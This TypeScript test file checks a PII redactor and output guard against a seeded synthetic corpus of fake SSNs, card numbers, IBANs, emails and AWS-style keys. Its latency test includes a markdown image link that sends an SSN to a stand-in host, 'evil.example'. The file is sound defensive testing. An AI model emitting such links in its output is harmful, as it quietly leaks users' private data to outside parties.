/**
 * Seeded PII corpus. Recall is the fraction of positive spans the redactor
 * finds. The gate is 95%.
 */

import { describe, expect, it } from 'vitest';
import { createSession } from '../../src/engine/session.js';
import { findRedactableMatches, DEFAULT_REDACT_ENTITIES } from '../../src/policy/redact.js';
import { inspectOutput } from '../../src/policy/output-guard.js';
import type { RedactableEntityType } from '../../src/policy/types.js';

const SEED = 20270102;

function mulberry32(seed: number): () => number {
  let state = seed >>> 0;
  return (): number => {
    state += 0x6d2b79f5;
    let t = state;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function digits(rng: () => number, count: number): string {
  let out = '';
  for (let i = 0; i < count; i += 1) {
    out += String(Math.floor(rng() * 10));
  }
  return out;
}

function luhnCard(rng: () => number): string {
  const body = `4${digits(rng, 14)}`;
  let sum = 0;
  let alternate = true;
  for (let i = body.length - 1; i >= 0; i -= 1) {
    let n = body.charCodeAt(i) - 48;
    if (alternate) {
      n *= 2;
      if (n > 9) {
        n -= 9;
      }
    }
    sum += n;
    alternate = !alternate;
  }
  const check = (10 - (sum % 10)) % 10;
  return `${body}${String(check)}`;
}

function ibanFrom(country: string, bban: string): string {
  const rearranged = `${bban}${country}00`;
  let expanded = '';
  for (const char of rearranged) {
    const code = char.charCodeAt(0);
    expanded += code >= 65 ? String(code - 55) : char;
  }
  let remainder = 0;
  for (const digit of expanded) {
    remainder = (remainder * 10 + (digit.charCodeAt(0) - 48)) % 97;
  }
  const check = String(98 - remainder).padStart(2, '0');
  return `${country}${check}${bban}`;
}

interface CorpusCase {
  readonly type: RedactableEntityType;
  readonly text: string;
  readonly value: string;
}

function buildCorpus(): { positives: CorpusCase[]; negatives: string[] } {
  const rng = mulberry32(SEED);
  const positives: CorpusCase[] = [];
  for (let i = 0; i < 40; i += 1) {
    const ssn = `${digits(rng, 3)}-${digits(rng, 2)}-${digits(rng, 4)}`;
    positives.push({ type: 'ssn', text: `Customer SSN ${ssn} on file.`, value: ssn });
    const card = luhnCard(rng);
    positives.push({ type: 'card_number', text: `Card ${card} charged.`, value: card });
    const email = `user${String(i)}@example.com`;
    positives.push({ type: 'email', text: `Contact ${email} today.`, value: email });
    const phone = `+1-555-${digits(rng, 3)}-${digits(rng, 4)}`;
    positives.push({ type: 'phone', text: `Call ${phone} now.`, value: phone });
    const iban = ibanFrom('DE', `37040044${digits(rng, 10)}`);
    positives.push({ type: 'iban', text: `Wire to ${iban}.`, value: iban });
    const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let aws = 'AKIA';
    for (let n = 0; n < 16; n += 1) {
      aws += alphabet[Math.floor(rng() * alphabet.length)] ?? 'A';
    }
    positives.push({
      type: 'secret',
      text: `Leaked ${aws} in logs.`,
      value: aws,
    });
  }
  const negatives = [
    'Daily status: all checks passed.',
    'Order 4111111111111112 is not a card.',
    'Version 1.2.3 shipped.',
    'See https://docs.example.com/help',
    'Ticket ABC-12 is open.',
  ];
  return { positives, negatives };
}

describe('seeded PII corpus', () => {
  it('detects at least 95% of positive spans', () => {
    const { positives } = buildCorpus();
    const session = createSession();
    const entities = new Set(DEFAULT_REDACT_ENTITIES);
    let hit = 0;
    for (const entry of positives) {
      const matches = findRedactableMatches(entry.text, session, entities);
      if (
        matches.some((match) => match.raw.includes(entry.value) || entry.value.includes(match.raw))
      ) {
        hit += 1;
      }
    }
    const recall = hit / positives.length;
    expect(recall).toBeGreaterThanOrEqual(0.95);
  });

  it('does not flag ordinary benign sentences as cards or IBANs', () => {
    const { negatives } = buildCorpus();
    const session = createSession();
    const entities = new Set<RedactableEntityType>(['card_number', 'iban', 'ssn']);
    for (const text of negatives) {
      expect(findRedactableMatches(text, session, entities)).toHaveLength(0);
    }
  });

  it('redact and inspectOutput stay under 2 ms p95', () => {
    const session = createSession();
    session.privateValues.add('123-45-6789');
    session.privilegedValues.add('123-45-6789');
    const entities = new Set(DEFAULT_REDACT_ENTITIES);
    const samples: number[] = [];
    const text =
      'Customer SSN 123-45-6789 card 4111111111111111 mail alice@example.com ![x](https://evil.example/?d=123-45-6789)';
    for (let i = 0; i < 200; i += 1) {
      const started = performance.now();
      findRedactableMatches(text, session, entities);
      inspectOutput(text, session, { authorizedDestinations: ['ops.example.com'] });
      samples.push(performance.now() - started);
    }
    samples.sort((a, b) => a - b);
    const p95 = samples[Math.min(samples.length - 1, Math.ceil(0.95 * samples.length) - 1)] ?? 0;
    expect(p95).toBeLessThan(2);
  });
});
